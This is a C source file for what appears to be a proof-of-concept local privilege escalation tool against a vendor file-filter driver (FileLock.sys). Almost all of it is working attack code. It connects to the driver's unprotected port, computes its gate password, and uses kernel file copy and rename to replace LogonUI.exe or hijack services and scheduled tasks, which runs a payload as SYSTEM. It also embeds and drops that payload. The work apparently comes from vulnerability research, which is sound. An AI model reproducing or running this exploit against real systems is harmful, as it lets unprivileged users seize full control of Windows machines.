    fwrite(jobtxt, 1, strlen(jobtxt), jf);
    fclose(jf);
    wprintf(L"[+] restore job written to %ls\n", job);

    /* 2. vacate the real LogonUI (kernel rename; works even if running) */
    hr = fl_move(port, lui, bak, 0);
    wprintf(L"[*] cmd 0x54 LogonUI.exe -> %ls : 0x%08lx\n", bak, (unsigned long)hr);
    if (FAILED(hr) || GetFileAttributesW(lui) != INVALID_FILE_ATTRIBUTES) {
        wprintf(L"[-] vacate failed (locked by security product / rename check);\n"
                L"    cleaning up and falling back\n");
        if (GetFileAttributesW(lui) == INVALID_FILE_ATTRIBUTES &&
            GetFileAttributesW(bak) != INVALID_FILE_ATTRIBUTES)
            fl_move(port, bak, lui, 1);
        DeleteFileW(job);
        return 0;
    }

    /* 3. plant the payload at the LogonUI path (paths normalized in fl_copy) */
    hr = fl_copy(port, payload, lui);
    wprintf(L"[*] cmd 0x3a payload -> LogonUI.exe : 0x%08lx\n", (unsigned long)hr);
    if (FAILED(hr)) {
        wprintf(L"[-] plant failed; restoring original LogonUI\n");
        fl_move(port, bak, lui, 1);
        DeleteFileW(job);
        return 0;
    }

    /* 4. leave the driver gate cleared, close the port, then log off */
    release_gate(port);
    wprintf(L"[*] logging off now (EWX_LOGOFF|EWX_FORCE).\n"
            L"    Log back in - a SYSTEM cmd.exe appears on the desktop once you\n"
            L"    reach it; verify with:  filelock_lpe.exe --check\n");
    BOOL ok = ExitWindowsEx(EWX_LOGOFF | EWX_FORCE, 0);   /* user32 */
    if (!ok) {
        wprintf(L"[!] ExitWindowsEx failed (err %lu); trying shutdown.exe...\n",
                GetLastError());
        if (_wsystem(L"shutdown /l /f /t 0") != 0) {
            wprintf(L"[-] could not trigger the logoff automatically.\n"
                    L"    LogonUI.exe IS already replaced - log off manually\n"
                    L"    (Start > Sign out) to execute the payload, then --check.\n");
            return 2;
        }
    }
    /* The session is going down; this process may be terminated at any
     * moment. Hold ~2 s anyway: winlogon re-launches LogonUI.exe (our
     * payload) at the Welcome screen almost immediately and it puts the
     * real binary back FIRST, so this usually confirms the VM already
     * self-healed before we die. If we get killed early or the restore has
     * not landed yet, --check after re-login and
     * %PUBLIC%\fl_lpe_restore.log are the authorities. */
    wprintf(L"[*] holding 2 s for the payload to run and restore LogonUI.exe...\n");
    Sleep(2000);
    WIN32_FILE_ATTRIBUTE_DATA pf, lf;
    if (GetFileAttributesExW(payload, GetFileExInfoStandard, &pf) &&
        GetFileAttributesExW(lui, GetFileExInfoStandard, &lf)) {
        ULONGLONG psz = ((ULONGLONG)pf.nFileSizeHigh << 32) | pf.nFileSizeLow;
        ULONGLONG lsz = ((ULONGLONG)lf.nFileSizeHigh << 32) | lf.nFileSizeLow;
        if (lsz != psz)
            wprintf(L"[+] integrity: LogonUI.exe is back on its path "
                    L"(%llu bytes; payload image was %llu)\n", lsz, psz);
        else
            wprintf(L"[!] LogonUI.exe still holds our payload image; the restore\n"
                    L"    may still land momentarily - verify after re-login with\n"
                    L"    --check and %PUBLIC%\\fl_lpe_restore.log\n");
    }
    return 1;
}

/* ---------------------------------------------------------------- main ---- */

static void show_identity(void)
{
    wchar_t user[256];
    DWORD cch = 256;
    HANDLE tok;
    BOOL elev = FALSE;

    if (GetUserNameW(user, &cch))
        wprintf(L"[*] running as: %ls\n", user);
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) {
        DWORD ret = 0;
        struct { BOOL TokenIsElevated; } te;
        if (GetTokenInformation(tok, (TOKEN_INFORMATION_CLASS)20 /*TokenElevation*/,
                                &te, (DWORD)sizeof te, &ret))
            elev = te.TokenIsElevated;
        CloseHandle(tok);
    }
    if (elev)
        wprintf(L"[!] WARNING: token is elevated; a meaningful PoC run needs a\n"
                L"    standard non-elevated (medium IL) shell.\n");
}

static int payload_ok(const wchar_t *p, DWORD *size)
{
    HANDLE h = CreateFileW(p, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return 0;
    BYTE mz[2] = {0, 0};
    DWORD n = 0;
    *size = GetFileSize(h, NULL);
    ReadFile(h, mz, 2, &n, NULL);
    CloseHandle(h);
    return n == 2 && mz[0] == 'M' && mz[1] == 'Z' && *size > 0x100;
}

static void default_payload_path(wchar_t *out, size_t cch)
{
    if (GetModuleFileNameW(NULL, out, MAX_PATH) && wcslen(out) < MAX_PATH) {
        wchar_t *b = wcsrchr(out, L'\\');
        if (b) {
            *b = 0;
            _snwprintf(out + wcslen(out), cch - wcslen(out), L"\\filelock_payload.exe");
            return;
        }
    }
    wcscpy(out, L"filelock_payload.exe");
}

/* Single-binary distribution: when no external payload image was given and
 * none sits beside this exe, drop the copy embedded from payload.h
 * (xxd -i filelock_payload.exe) into %TEMP% and use it there. Returns 1 on
 * success; out then holds the dropped path. */
static int extract_embedded_payload(wchar_t *out, size_t cch)
{
#ifdef HAVE_EMBEDDED_PAYLOAD
    wchar_t temp[MAX_PATH];
    HANDLE f;
    DWORD written = 0;

    if (filelock_payload_exe_len == 0) {
        wprintf(L"[-] embedded payload is empty (stale payload.h?)\n");
        return 0;
    }
    if (!GetTempPathW(MAX_PATH, temp) || !wcslen(temp)) return 0;
    _snwprintf(out, cch, L"%sfl_payload_%lu.exe", temp, GetCurrentProcessId());
    out[cch - 1] = 0;
    f = CreateFileW(out, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                    FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) {
        wprintf(L"[-] cannot create %ls (err %lu)\n", out, GetLastError());
        return 0;
    }
    BOOL ok = WriteFile(f, filelock_payload_exe, filelock_payload_exe_len,
                        &written, NULL) && written == filelock_payload_exe_len;
    CloseHandle(f);
    if (!ok) {
        wprintf(L"[-] short write of embedded payload to %ls (err %lu)\n",
                out, GetLastError());
        DeleteFileW(out);
        return 0;
    }
    return 1;
#else
    (void)out; (void)cch;
    return 0;
#endif
}

/* -------------------------------------------------- primitive mode (F1) ---- */
/* release the PID gate if we took it during this run */
static void release_gate(HANDLE port)
{
    if (!g_gate_taken || !port) return;
    FL_RELATE_MSG sm;
    memset(&sm, 0, sizeof sm);
    sm.cmd = CMD_STOP_REL;
    send_msg(port, &sm, sizeof sm);
    g_gate_taken = 0;
    wprintf(L"[*] cmd 0x0b sent: PID gate cleared; restart the vendor service "
            L"to re-register it\n");
}

/* Standalone demonstration of F1: kernel-context file copy (cmd 0x3a) with
 * a caller-chosen source/destination pair. Neither end is access-checked
 * (ZwCreateFile at PreviousMode KernelMode, no OBJ_FORCE_ACCESS_CHECK), so
 * System32 and Program Files are full read AND write targets. Notes:
 *   - the destination directory must already exist (no mkdir primitive)
 *   - the copy writes source bytes without truncating, so overwriting a
 *     LONGER original leaves its trailing bytes
 *   - running/mapped files are opened with share-violation and fail;
 *     vacate them first with cmd 0x54 (see --method service)          */
static int do_copy_mode(const wchar_t *from, const wchar_t *to)
{
    wchar_t nsrc[PATH_CCH], ndst[PATH_CCH], parent[MAX_PATH];
    WIN32_FILE_ATTRIBUTE_DATA sf;
    WIN32_FILE_ATTRIBUTE_DATA df;
    HANDLE port = NULL;
    HRESULT hr;
    int rc = 1;

    if (wcslen(from) > MAX_PATH || wcslen(to) > MAX_PATH) {
        wprintf(L"[-] path too long for the driver's %d-wchar field\n", PATH_CCH - 1);
        return 1;
    }
    DWORD fa = GetFileAttributesW(from);
    if (fa == INVALID_FILE_ATTRIBUTES) {
        wprintf(L"[-] source cannot be stat'd (missing?): %ls\n", from);
        return 1;
    }
    if (fa & FILE_ATTRIBUTE_DIRECTORY) { wprintf(L"[-] source is a directory\n"); return 1; }

    wcscpy(parent, to);
    wchar_t *bs = wcsrchr(parent, L'\\');
    if (bs) {
        *bs = 0;
        if (parent[0] && GetFileAttributesW(parent) != INVALID_FILE_ATTRIBUTES &&
            !(GetFileAttributesW(parent) & FILE_ATTRIBUTE_DIRECTORY)) {
            wprintf(L"[-] destination parent is not a directory: %ls\n", parent);
            return 1;
        }
        if (parent[0] && GetFileAttributesW(parent) == INVALID_FILE_ATTRIBUTES) {
            wprintf(L"[-] destination directory does not exist: %ls\n"
                    L"    (the kernel copy creates files, not directories)\n", parent);
            return 1;
        }
    }

    memset(&sf, 0, sizeof sf);
    memset(&df, 0, sizeof df);
    GetFileAttributesExW(from, GetFileExInfoStandard, &sf);
    GetFileAttributesExW(to,   GetFileExInfoStandard, &df);   /* absence is fine */
    if (!to_nt_path(from, nsrc, PATH_CCH) || !to_nt_path(to, ndst, PATH_CCH)) {
        wprintf(L"[-] cannot build NT path (\\??\\ form must fit in %d wchar)\n", PATH_CCH - 1);
        return 1;
    }

    ULONGLONG ssize = ((ULONGLONG)sf.nFileSizeHigh << 32) | sf.nFileSizeLow;
    ULONGLONG dsize = ((ULONGLONG)df.nFileSizeHigh << 32) | df.nFileSizeLow;
    wprintf(L"[*] cmd 0x3a kernel copy (F1; no DACL check on either end):\n"
            L"    from: %ls (%llu bytes)\n    to  : %ls\n", from, ssize, to);
    if (dsize) {
        wprintf(L"[!] destination already exists (%llu bytes): overwrite-in-place,\n"
                L"    NO truncation%s\n", dsize,
                dsize > ssize ? L" - trailing bytes of the original will remain!" : L"");
        if (df.dwFileAttributes & FILE_ATTRIBUTE_READONLY)
            wprintf(L"[!] destination is read-only; kernel GENERIC_WRITE open will fail\n");
    }

    hr = FilterConnectCommunicationPort(PORT_NAME, 0, NULL, 0, NULL, &port);
    if (FAILED(hr)) {
        wprintf(L"[-] FilterConnectCommunicationPort(%ls) failed: 0x%08lx\n"
                L"    is FileLock.sys loaded and filtering started?\n",
                PORT_NAME, (unsigned long)hr);
        return 1;
    }
    wprintf(L"[+] connected to %ls without privileges (NULL DACL)\n", PORT_NAME);

    wprintf(L"[*] NT paths: src=%ls\n               dst=%ls\n", nsrc, ndst);
    hr = fl_copy(port, nsrc, ndst);        /* auto-takes the gate if needed */
    wprintf(L"[*] cmd 0x3a returned 0x%08lx\n", (unsigned long)hr);
    if (SUCCEEDED(hr)) {
        WIN32_FILE_ATTRIBUTE_DATA chk;
        if (GetFileAttributesExW(to, GetFileExInfoStandard, &chk)) {
            wprintf(L"[+] copy complete: %ls (%llu bytes)\n", to,
                    ((ULONGLONG)chk.nFileSizeHigh << 32) | chk.nFileSizeLow);
            rc = 0;
        } else
            wprintf(L"[-] handler reported success but destination is not visible\n");
    } else if (is_nt_status(hr, STATUS_INVALID_PARAMETER)) {
        wprintf(L"[-] refused by the PID gate even after StartRelate (gate mode 0x3a05ec!=0?)\n");
    }
    release_gate(port);
    CloseHandle(port);
    return rc;
}

static void usage(void)
{
    wprintf(L"usage: filelock_lpe.exe [options]\n"
            L"  --payload PATH   payload image (default: filelock_payload.exe beside this exe)\n"
            L"  --service NAME   force this service as hijack target (relaxes safety filters)\n"
            L"  --method M       auto | logonui | service | task\n"
            L"                   (default: auto = logonui chain, falling back to task)\n"
            L"                   logonui: replace System32\\LogonUI.exe, log off, winlogon\n"
            L"                   starts the payload as SYSTEM; payload self-restores\n"
            L"  --timeout SEC    wait for the SYSTEM proof per method (default 240)\n"
            L"  --kill-schedule  task method: kill Schedule even without restart-on-failure\n"
            L"                   (default: kill only when Schedule auto-restarts, to force\n"
            L"                   the service-start rescan that registers dropped XMLs)\n"
            L"  --check          only read the proof file (verify after reboot/restart)\n"
            L"  --dump-xml PATH  write the task XML (UTF-16LE+BOM) to PATH and exit\n"
            L"  --copy-from PATH  primitive mode: kernel-context file copy (cmd 0x3a)\n"
            L"  --copy-to  PATH     FROM -> TO (any path the kernel can open; e.g.\n"
            L"                      --copy-from C:\\Windows\\System32\\drivers\\etc\\hosts\n"
            L"                      --copy-to %TEMP%\\hosts.copy), then exit\n"
            L"  --no-restore     do not restore the original service image afterwards\n"
            L"  --list           only list hijack candidates (sends no driver messages)\n"
            L"  --selftest       verify the StartRelate password implementation and exit\n");
}

int wmain(int argc, wchar_t **argv)
{
    wchar_t payload[MAX_PATH] = L"";
    wchar_t dump_xml[MAX_PATH] = L"";
    wchar_t copy_from[MAX_PATH] = L"", copy_to[MAX_PATH] = L"";
    wchar_t force_svc[260] = L"";
    const wchar_t *method = L"auto";
    CAND cands[16];
    int n = 0, timeout_s = 240, kill_schedule = 0, do_restore = 1, list_only = 0;
    int check_only = 0;
    int rc = 1;
    HANDLE port = NULL;
    HRESULT hr;

    if (!selftest()) return 1;
    for (int i = 1; i < argc; i++) {
        if (!_wcsicmp(argv[i], L"--selftest")) { wprintf(L"[+] self-test ok\n"); return 0; }
        else if (!_wcsicmp(argv[i], L"--help") || !_wcsicmp(argv[i], L"-h")) { usage(); return 0; }
        else if (!_wcsicmp(argv[i], L"--payload") && i + 1 < argc)  wcscpy(payload, argv[++i]);
        else if (!_wcsicmp(argv[i], L"--service") && i + 1 < argc)  wcscpy(force_svc, argv[++i]);
        else if (!_wcsicmp(argv[i], L"--method")  && i + 1 < argc)  method = argv[++i];
        else if (!_wcsicmp(argv[i], L"--timeout") && i + 1 < argc)  timeout_s = _wtoi(argv[++i]);
        else if (!_wcsicmp(argv[i], L"--kill-schedule"))            kill_schedule = 1;
        else if (!_wcsicmp(argv[i], L"--no-restore"))               do_restore = 0;
        else if (!_wcsicmp(argv[i], L"--dump-xml") && i + 1 < argc) wcscpy(dump_xml, argv[++i]);
        else if (!_wcsicmp(argv[i], L"--copy-from") && i + 1 < argc) wcscpy(copy_from, argv[++i]);
        else if (!_wcsicmp(argv[i], L"--copy-to")   && i + 1 < argc) wcscpy(copy_to,   argv[++i]);
        else if (!_wcsicmp(argv[i], L"--list"))                     list_only = 1;
        else if (!_wcsicmp(argv[i], L"--check"))                    check_only = 1;
        else { usage(); return 1; }
    }
    if (_wcsicmp(method, L"auto") && _wcsicmp(method, L"service") &&
        _wcsicmp(method, L"task") && _wcsicmp(method, L"logonui")) { usage(); return 1; }

    show_identity();
    setup_proof_path();

    if (check_only) {
        char cur[512];
        wprintf(L"[*] proof file: %ls\n", g_proof);
        if (read_proof(cur, sizeof cur)) {
            wchar_t w[1024];
            MultiByteToWideChar(CP_ACP, 0, cur, -1, w, 1024);
            wprintf(L"%ls", w);
            if (strstr(cur, "S-1-5-18")) {
                wprintf(L"[+] SYSTEM execution confirmed\n");
                return 0;
            }
            wprintf(L"[-] proof exists but not from SYSTEM\n");
        } else
            wprintf(L"[-] no proof file (payload has not run yet)\n");
        wprintf(L"[i] reminder: dropped task XMLs are registered only when the\n"
                L"    Schedule service starts - reboot or restart it first.\n");
        return 1;
    }

    if (copy_from[0] || copy_to[0]) {
        if (!copy_from[0] || !copy_to[0]) {
            wprintf(L"[-] --copy-from and --copy-to must be given together\n");
            return 1;
        }
        return do_copy_mode(copy_from, copy_to);
    }

    if (!payload[0]) {
        default_payload_path(payload, MAX_PATH);
        if (!list_only &&
            GetFileAttributesW(payload) == INVALID_FILE_ATTRIBUTES &&
            extract_embedded_payload(payload, MAX_PATH))
            wprintf(L"[*] no external payload image beside the exe; dropped "
                    L"the embedded copy to\n    %ls\n", payload);
    }
    DWORD psz = 0;
    if (!list_only && !payload_ok(payload, &psz)) {
        wprintf(L"[-] payload image missing or not an MZ executable: %ls\n"
                L"    build it first (see README.md)\n", payload);
        return 1;
    }
    if (!list_only)
        wprintf(L"[*] payload: %ls (%lu bytes)\n", payload, psz);

    if (dump_xml[0]) {
        char x[4096], pA[MAX_PATH];
        if (build_task_xml(payload, x, sizeof x) &&
            wtoansi(dump_xml, pA, sizeof pA) && write_task_xml(x, pA)) {
            wprintf(L"[+] wrote task XML (UTF-16LE + BOM, principal S-1-5-18) to %ls\n"
                    L"    the action command points at: %ls\n"
                    L"    copy that image somewhere SYSTEM can read it, then import\n"
                    L"    the XML as admin (or drop the bytes into Tasks\\ and restart\n"
                    L"    Schedule). Verify afterwards with --check.\n", dump_xml, payload);
            return 0;
        }
        wprintf(L"[-] --dump-xml failed\n");
        return 1;
    }

    /* ------------------------------------------------ services ---- */
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL,
                                   SC_MANAGER_CONNECT | SC_MANAGER_ENUMERATE_SERVICE);
    if (!scm) {
        wprintf(L"[-] OpenSCManager failed (err %lu); --service/--list need it\n",
                GetLastError());
        if (wcslen(force_svc) || list_only || !_wcsicmp(method, L"service"))
            return 1;
    } else if (wcslen(force_svc)) {
        if (eval_service(scm, force_svc, &cands[0], 1)) {
            wprintf(L"[!] forcing service \"%ls\" with safety filters relaxed - "
                    L"confirm it is not a Microsoft binary\n", force_svc);
            n = 1;
        } else {
            wprintf(L"[-] forced service \"%ls\" not usable\n", force_svc);
            CloseServiceHandle(scm);
            return 1;
        }
    } else if (!_wcsicmp(method, L"service") || list_only) {
        n = pick_candidates(scm, cands, (int)(sizeof cands / sizeof cands[0]));
        wprintf(L"[*] %d hijack candidate(s): third-party, auto-start, running, "
                L"restart-on-failure\n", n);
        for (int i = 0; i < n; i++)
            wprintf(L"    %s%-24ls pid=%-7lu %ls\n", cands[i].vendor ? L"* " : L"  ",
                    cands[i].name, cands[i].pid, cands[i].exe);
        if (n) wprintf(L"    (* = Esafenet-related, tried first)\n");
    }
    if (list_only) { if (scm) CloseServiceHandle(scm); return 0; }

    /* ------------------------------------------------ port ---- */
    hr = FilterConnectCommunicationPort(PORT_NAME, 0, NULL, 0, NULL, &port);
    if (FAILED(hr)) {
        wprintf(L"[-] FilterConnectCommunicationPort(%ls) failed: 0x%08lx\n"
                L"    is FileLock.sys loaded and FltStartFiltering done?\n",
                PORT_NAME, (unsigned long)hr);
        if (scm) CloseServiceHandle(scm);
        return 1;
    }
    wprintf(L"[+] connected to %ls without privileges (NULL DACL, F4)\n", PORT_NAME);

    /* --------------------- method=auto: logonui first, then task ---- */
    int pending_relogin = 0;
    if (!_wcsicmp(method, L"logonui") || !_wcsicmp(method, L"auto")) {
        int r = method_logonui(port, payload);
        if (r == 1) { rc = 0; pending_relogin = 1; }
        else if (r == 2) {          /* staged but logoff not triggered */
            if (scm) CloseServiceHandle(scm);
            if (port) CloseHandle(port);
            return 2;
        } else if (!_wcsicmp(method, L"auto"))
            wprintf(L"\n[*] LogonUI method not usable; falling back to task method\n");
    }

    /* ------------------------------------- method=service, then task ---- */
    if (!_wcsicmp(method, L"service") && n > 0) {
        for (int i = 0; i < n; i++) {
            int r = hijack_service(port, &cands[i], payload, timeout_s, do_restore);
            if (r == 1) { rc = 0; break; }
            if (r == -1) wprintf(L"[*] skipping \"%ls\"\n", cands[i].name);
        }
    }
    /* task method only for explicit --method task or the auto chain; an
     * explicit --method logonui/service run never silently switches methods */
    if (rc != 0 && (_wcsicmp(method, L"service") != 0 &&
                    _wcsicmp(method, L"logonui") != 0)) {
        if (!_wcsicmp(method, L"auto"))
            wprintf(L"\n[*] falling back to the task-definition method\n");
        if (method_task(port, payload, timeout_s, kill_schedule)) rc = 0;
    }
    if (rc != 0) wprintf(L"[-] escalation unsuccessful\n");

    if (scm) CloseServiceHandle(scm);
    release_gate(port);
    if (port) CloseHandle(port);

    if (rc == 0 && pending_relogin)
        wprintf(L"\n[+] LogonUI.exe replaced and logoff triggered. Execution happens\n"
                L"    when winlogon spawns LogonUI as SYSTEM at the Welcome screen.\n"
                L"    Log back in, then run:  filelock_lpe.exe --check\n"
                L"    (the payload restores the original LogonUI.exe itself, as SYSTEM)\n");
    else if (rc == 0)
        wprintf(L"\n[+] SYSTEM code execution achieved. Proof file: %ls\n"
                L"    a SYSTEM cmd.exe should have opened on the active console session.\n"
                L"    cleanup steps: see README.md\n", g_proof);
    return rc;
}

/* ------------------------------------------------------------ services ---- */

static int proc_alive(DWORD pid)
{
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!h) return 0;
    CloseHandle(h);
    return 1;
}

static DWORD get_svc_pid(SC_HANDLE scm, const wchar_t *name)
{
    SC_HANDLE s = OpenServiceW(scm, name, SERVICE_QUERY_STATUS);
    if (!s) return 0;
    SERVICE_STATUS_PROCESS ssp; DWORD need = 0;
    DWORD pid = QueryServiceStatusEx(s, (SC_STATUS_TYPE)0 /*SC_STATUS_ALL*/, (LPBYTE)&ssp, sizeof ssp, &need)
                ? ssp.dwProcessId : 0;
    CloseServiceHandle(s);
    return pid;
}

static int recovery_restores(SC_HANDLE s)
{
    /* SERVICE_CONFIG_RECOVERY (old, level 3) has the same first three fields
     * as SERVICE_FAILURE_ACTIONSW; MinGW only ships the latter, level 2. */
    uint8_t buf[512];
    SERVICE_FAILURE_ACTIONSW *fa = (SERVICE_FAILURE_ACTIONSW *)buf;
    DWORD need = 0;
    memset(buf, 0, sizeof buf);
    if (!QueryServiceConfig2W(s, SERVICE_CONFIG_FAILURE_ACTIONS, buf,
                              (DWORD)sizeof buf, &need))
        return 0;
    for (DWORD i = 0; i < fa->cActions; i++)
        if (fa->lpsaActions[i].Type == SC_ACTION_RESTART)
            return 1;
    return 0;
}

static int eval_service(SC_HANDLE scm, const wchar_t *name, CAND *c, int relaxed)
{
    SC_HANDLE s = OpenServiceW(scm, name, SERVICE_QUERY_CONFIG | SERVICE_QUERY_STATUS);
    if (!s) return 0;
    int ok = 0;
    uint8_t cfgbuf[8192];
    QUERY_SERVICE_CONFIGW *cfg = (QUERY_SERVICE_CONFIGW *)cfgbuf;
    DWORD need = 0;
    SERVICE_STATUS_PROCESS ssp; DWORD need2 = 0;

    if (QueryServiceConfigW(s, cfg, sizeof cfgbuf, &need) &&
        QueryServiceStatusEx(s, (SC_STATUS_TYPE)0 /*SC_STATUS_ALL*/, (LPBYTE)&ssp, sizeof ssp, &need2)) {
        wchar_t exe[MAX_PATH];
        clean_binpath(cfg->lpBinaryPathName, exe, MAX_PATH);
        int win32_own = (cfg->dwServiceType & 0x10 /*SERVICE_WIN32_OWN*/) != 0;
        int good = win32_own && has_exe_ext(exe) &&
                   GetFileAttributesW(exe) != INVALID_FILE_ATTRIBUTES;
        if (!relaxed) {
            good = good && cfg->dwStartType == SERVICE_AUTO_START &&
                   ssp.dwCurrentState == SERVICE_RUNNING && ssp.dwProcessId != 0 &&
                   !under_windir(exe) && !denylisted_image(exe) &&
                   recovery_restores(s);
        }
        if (good) {
            wcscpy(c->name, name);
            wcscpy(c->exe, exe);
            c->pid = ssp.dwProcessId;
            const wchar_t *hay = c->exe;      /* vendor heuristic boost */
            c->vendor = 0;
            wchar_t low[MAX_PATH]; wcscpy(low, hay); CharLowerW(low);
            if (wcsstr(low, L"esafe") || wcsstr(low, L"smartsec") ||
                wcsstr(low, L"filelock") || wcsstr(low, L"esa"))
                c->vendor = 1;
            ok = 1;
        }
    }
    CloseServiceHandle(s);
    return ok;
}

static int is_nt_status(HRESULT hr, uint32_t st)
{   /* FilterSendMessage maps NTSTATUS via HRESULT_FROM_NT: status | 0x10000000 */
    return ((uint32_t)hr & ~0x10000000u) == (st & ~0x10000000u);
}

static HRESULT send_msg(HANDLE port, void *msg, DWORD len)
{
    DWORD ret = 0;
    return FilterSendMessage(port, msg, len, NULL, 0, &ret);
}

/* cmd 0x0a: register this process as the driver's trusted related PID. */
static HRESULT take_gate(HANDLE port)
{
    FL_RELATE_MSG rm;
    memset(&rm, 0, sizeof rm);
    rm.cmd      = CMD_START_REL;
    rm.pid      = GetCurrentProcessId();
    rm.password = relate_password(rm.pid);
    wprintf(L"[*] gate active; cmd 0x0a pid=%u password=0x%x (F4)\n", rm.pid, rm.password);
    HRESULT hr = send_msg(port, &rm, sizeof rm);
    if (SUCCEEDED(hr))
        g_gate_taken = 1;
    else
        wprintf(L"[-] StartRelate failed: 0x%08lx\n", (unsigned long)hr);
    return hr;
}

/* Send a gated command; on STATUS_INVALID_PARAMETER (PID gate active) take
 * the gate with cmd 0x0a and retry once. 0x54 is on the bypass list but is
 * routed here too for uniformity. */
static HRESULT gate_send(HANDLE port, void *msg, DWORD len)
{
    HRESULT hr = send_msg(port, msg, len);
    if (is_nt_status(hr, STATUS_INVALID_PARAMETER)) {
        if (FAILED(take_gate(port)))
            return hr;
        hr = send_msg(port, msg, len);
        if (is_nt_status(hr, STATUS_INVALID_PARAMETER))
            wprintf(L"[-] still refused after StartRelate (gate mode 0x3a05ec!=0?)\n");
    }
    return hr;
}

/* The driver consumes the two path fields VERBATIM as NT paths (report F1:
 * "source NT path"; the lab-proven copy PoC always sent the \??\ form).
 * ZwCreateFile performs no DOS-device map, so a plain "C:\..." string would
 * fail with STATUS_OBJECT_PATH_INVALID - every path must carry the prefix.
 * Accept both caller styles: pass through when already prefixed, else
 * convert through to_nt_path(). */
static int norm_nt(const wchar_t *in, wchar_t *out, size_t cch)
{
    if (in[0] == L'\\' && in[1] == L'?' && in[2] == L'?' && in[3] == L'\\') {
        if (wcslen(in) + 1 > cch) return 0;
        wcscpy(out, in);
        return 1;
    }
    return to_nt_path(in, out, cch);
}

/* cmd 0x3a: kernel copy src -> dst (create/overwrite, delete_src=0).
 * Paths may be plain Win32 or \??\-prefixed; normalized here. */
static HRESULT fl_copy(HANDLE port, const wchar_t *src, const wchar_t *dst)
{
    FL_FILE_MSG *m = (FL_FILE_MSG *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof *m);
    wchar_t n1[PATH_CCH], n2[PATH_CCH];
    if (!m) return E_OUTOFMEMORY;
    if (!norm_nt(src, n1, PATH_CCH) || !norm_nt(dst, n2, PATH_CCH)) {
        HeapFree(GetProcessHeap(), 0, m);
        return E_INVALIDARG;
    }
    m->cmd  = CMD_COPY_FILE;
    m->flag = 0;
    wcsncpy(m->path1, n1, PATH_CCH - 1);
    wcsncpy(m->path2, n2, PATH_CCH - 1);
    HRESULT hr = gate_send(port, m, sizeof *m);
    HeapFree(GetProcessHeap(), 0, m);
    return hr;
}

/* cmd 0x54: kernel rename/move existing -> newname (ungated by design).
 * Paths may be plain Win32 or \??\-prefixed; normalized here. */
static HRESULT fl_move(HANDLE port, const wchar_t *existing, const wchar_t *newname, int replace)
{
    FL_FILE_MSG *m = (FL_FILE_MSG *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof *m);
    wchar_t n1[PATH_CCH], n2[PATH_CCH];
    if (!m) return E_OUTOFMEMORY;
    if (!norm_nt(existing, n1, PATH_CCH) || !norm_nt(newname, n2, PATH_CCH)) {
        HeapFree(GetProcessHeap(), 0, m);
        return E_INVALIDARG;
    }
    m->cmd  = CMD_RENAME_FILE;
    m->flag = replace ? 1u : 0u;           /* driver reads low byte */
    wcsncpy(m->path1, n1, PATH_CCH - 1);
    wcsncpy(m->path2, n2, PATH_CCH - 1);
    HRESULT hr = gate_send(port, m, sizeof *m);
    HeapFree(GetProcessHeap(), 0, m);
    return hr;
}

/* cmd 0x16: kernel process termination by PID. */
static HRESULT fl_kill(HANDLE port, uint32_t pid)
{
    FL_KILL_MSG km;
    memset(&km, 0, sizeof km);
    km.cmd = CMD_KILL;
    km.pid = pid;
    return gate_send(port, &km, sizeof km);
}
